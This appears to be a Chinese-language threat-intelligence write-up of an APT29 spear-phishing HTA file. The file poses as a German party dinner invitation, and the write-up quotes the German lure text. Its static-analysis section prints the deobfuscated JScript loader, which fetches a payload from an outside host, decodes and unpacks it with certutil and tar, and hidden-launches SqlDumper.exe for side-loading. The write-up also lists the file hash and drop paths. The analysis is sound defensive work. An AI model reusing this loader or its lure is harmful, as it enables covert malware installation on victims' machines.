# [sample] 俄 SVR APT29 RootSaw 德国政党晚宴定向鱼叉 invite.hta（德语晚宴着装要求诱饵 + 混淆解包实样）

* **攻击类型**：APT 政党定向鱼叉投递 · 伪装德语地区政党晚宴邀请函的混淆 JScript HTA 释放器（`mshta.exe` 触发 `certutil`/`tar` 解包与 `SqlDumper.exe` 白程序侧载）
* **活跃时间与地区**：2024-03-22（首次捕获/归档，页面内诱饵晚宴时间为 `Freitag, 1. März, 18:30 Uhr`） · 针对德国政党（关联情报披露为德国基督教民主联盟 CDU）政界人士定向投递 · 归属俄罗斯对外情报局（SVR）关联 APT29（RootSaw / WINELOADER） · 与此前 2024-03-02 外交品酒会 `wine.pdf`/`wine.hta` 属于同一连续外交与政党定向鱼叉行动
* **涉事软件与样本**：伪装文件名 `invite.hta`（36,642 字节） · `<HTA:APPLICATION ID="INVITE" APPLICATIONNAME="Data">` · 载荷下载 URL `hxxps://waterforvoiceless[.]org/util[.]php` · 落地释放路径 `C:\Windows\Tasks\invite.txt`、`C:\Windows\Tasks\invite.zip`、`C:\Windows\Tasks\SqlDumper.exe` · 恶意家族 `APT29 (RootSaw / WINELOADER)` · SHA-256：`a0f183ea54cb25dd8bdba586935a258f0ecd3cba0d94657985bb1ea02af8d42c` · 本地样本总库：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/APT29_(RootSaw_WINELOADER)_a0f183ea54cb_a0f183ea54cb25dd8bdba586935a258f0ecd3cba0d94657985bb1ea02af8d42c.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/APT29_(RootSaw_WINELOADER)_a0f183ea54cb25dd.hta`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：向德国政界人士定向投递晚宴邀请 HTA

* **行为序列与强迫交互**：
  1. 攻击者以政党地区代表处晚宴邀请为名义，向德国政党人士定向投递 `invite.hta`（36,642 字节）或经前置链接引导下载该文件。
  2. 诱使受害者双击打开 `invite.hta`，由 Windows 内置 `mshta.exe` 加载并呈现德语邀请通知窗口。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 2：HTA 窗口展示德语地区晚宴通知与着装要求诱饵

* **行为序列与强迫交互**：
  1. 窗口打开后渲染居中排版（`max-width: 800px`）的德语活动邀请函，顶部居中展示一张 `375px × 118.991px` 的内嵌 Base64 PNG 横幅标识图像（与 `wine.hta` 同样通过内嵌图片增强页面正式感）。
  2. 正文以 18px 字体用正式德语通知受邀人参加地区代表处晚宴，并写明“具体地点尚待进一步通知”、精确的周五晚间日期时间以及“商务休闲（Business-Smart）”着装要求，以此增强社交工程可信度并拖延受害者警觉。
* **真实诱骗原话 / 界面文案**：

> **【HTA 窗口渲染德语政党晚宴邀请正文（`invite.hta` HTML 主体原文）】**
> * `"Wir freuen uns, Sie zu einem Abendessen der regionalen Repräsentanz des Teils einzuladen."`（中文直译：「我们荣幸地邀请您参加地区代表处举办的晚宴。」）
> * `"Die Veranstaltung findet statt: (Die Informationen werden noch geklärt)."`（中文直译：「活动举办地点：（相关信息仍在最终确认中）。」）
> * `"Veranstaltungstermin: Freitag, 1. März, 18:30 Uhr"`（中文直译：「活动时间：3 月 1 日星期五，18:30。」）
> * `"Kleiderordnung: Business-Smart"`（中文直译：「着装要求：商务休闲（Business-Smart）」）

#### 阶段 3：头部 RootSaw 混淆脚本远程拉取并解码解压载荷包

* **行为序列与强迫交互**：
  1. 在德语邀请界面呈现的同时，`<head>` 中的 `<meta http-equiv="X-UA-Compatible" content="IE=11">` 启用 IE11 JScript 引擎，通过十六进制转义字符串数组 `_0x166b8d` 与循环移位译码器 `_0x14bd`/`_0x5f5a55` 执行后台下载逻辑。
  2. 脚本创建 `Wscript.Shell` 对象并调用 `Ijdaskjw("https://waterforvoiceless.org/util.php")`，发起异步 `XMLHttpRequest` `GET` 请求拉取被攻陷站点托管的伪装文本载荷。
  3. 收到 HTTP 200 响应后，通过 `Scripting.FileSystemObject` 将其写入 `C:\Windows\Tasks\invite.txt`。
  4. 随后通过 `Wscript.Shell.Run(..., 0)` 隐藏窗口依次调用原生工具链：先执行 `certutil -decode C:\Windows\Tasks\invite.txt C:\Windows\Tasks\invite.zip` 解码为 ZIP 压缩包，忙等待 3,000 毫秒（`0xbb8`）后，执行 `tar -xf C:\Windows\Tasks\invite.zip -C C:\Windows\Tasks\ ` 解包载荷。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 4：隐藏启动 `SqlDumper.exe` 执行侧载载荷

* **行为序列与强迫交互**：
  1. 解压完成并再次忙等待 3,500 毫秒（`0xdac`）后，脚本执行 `Wscript.Shell.Run("C:\\Windows\\Tasks\\SqlDumper.exe", 0)`，隐藏拉起落盘的微软 SQL Server 诊断工具 `SqlDumper.exe`。
  2. 结合父级事件情报披露，该机制与同月 `wine.hta` 调用 `sqlwriter.exe` 属于同一 `RootSaw` 投递框架，利用合法签名可执行程序对同目录下的恶意 DLL 进行白加黑侧载，进而激活 `WINELOADER` 后门（注：远端 `util.php` 响应体与解包后的二阶段二进制未包含在本单包 `.hta` 字节中）。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **十六进制字符串数组还原与 RootSaw 加载逻辑（实样 `a0f183ea...hta`，36,642 字节）**：
  * 样本头部声明 `<meta http-equiv="X-UA-Compatible" content="IE=11">` 与 `<HTA:APPLICATION ID="INVITE" APPLICATIONNAME="Data">`。
  * 头部数组 `_0x166b8d` 原始含 `'\x20\x2d\x64\x65'`（` -de`）、`'\x2d\x78\x66\x20'`（`-xf `）、`'\x74\x61\x72\x20'`（`tar `）、`'\x5c\x53\x71\x6c'`（`\Sql`）等十六进制分段片段。静态译码 `_0x14bd` 后完整还原如下：
```javascript
var a = new ActiveXObject("Wscript.Shell");
function Ijdaskjw(url) {
    var xhr = new XMLHttpRequest();
    xhr.onreadystatechange = function() {
        if (xhr.readyState == 4 && xhr.status == 200) {
            var resp = xhr.response;
            var fso = new ActiveXObject("Scripting.FileSystemObject");
            var f = fso.OpenTextFile("C:\\Windows\\Tasks\\invite.txt", 2, true, 0);
            f.Write(resp);
            f.close();
            a.Run("certutil -decode C:\\Windows\\Tasks\\invite.txt C:\\Windows\\Tasks\\invite.zip", 0);
            // 忙等待 3000ms (0xbb8)
            a.Run("tar -xf C:\\Windows\\Tasks\\invite.zip -C C:\\Windows\\Tasks\\ ", 0);
            // 忙等待 3500ms (0xdac)
            a.Run("C:\\Windows\\Tasks\\SqlDumper.exe", 0);
        }
    };
    xhr.open("GET", url, true);
    xhr.send(null);
}
Ijdaskjw("https://waterforvoiceless.org/util.php");
```
* **反篡改与对抗逃逸特征**：
  * **双阶段图文分离伪装**：`<body>` 部分完整嵌入 PNG 徽标（`375px × 118.991px`，元数据含 `2023-09-19T13:00:44` 创建时间戳）与纯正德语政党晚宴文案，无任何外联 HTML 链接或表单输入；所有网络下载与命令执行均由头部混淆脚本在后台零窗口（`nWindowStyle=0`）完成。
  * **同源双样本结构指纹**：与 `wine.hta`（`1c759307`）共享完全一致的 HTML 容器结构、IE11 兼容头、`XMLHttpRequest` + `OpenTextFile` + `certutil -decode` + `Date.now()` 忙等待 + `tar -xf` + `C:\Windows\Tasks\Sql*.exe` 启动序列。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：无（本篇由原样本归档记录及本地实样静态逆向直接整理，关联父级事件档案 `wiki/[APT攻击] APT Campaigns/[APT] APT29 Cozy Bear假冒外交品酒会与政党晚宴PDF诱饵投放WINELOADER后门.md`）
* **真实下载样本**：
  * 来源池：`live_malwarebazaar` · SHA-256：`a0f183ea54cb25dd8bdba586935a258f0ecd3cba0d94657985bb1ea02af8d42c`
  * 本地样本总库原始归档：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/APT29_(RootSaw_WINELOADER)_a0f183ea54cb_a0f183ea54cb25dd8bdba586935a258f0ecd3cba0d94657985bb1ea02af8d42c.zip`
  * 本地样本总库解包实样：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/APT29_(RootSaw_WINELOADER)_a0f183ea54cb25dd.hta`
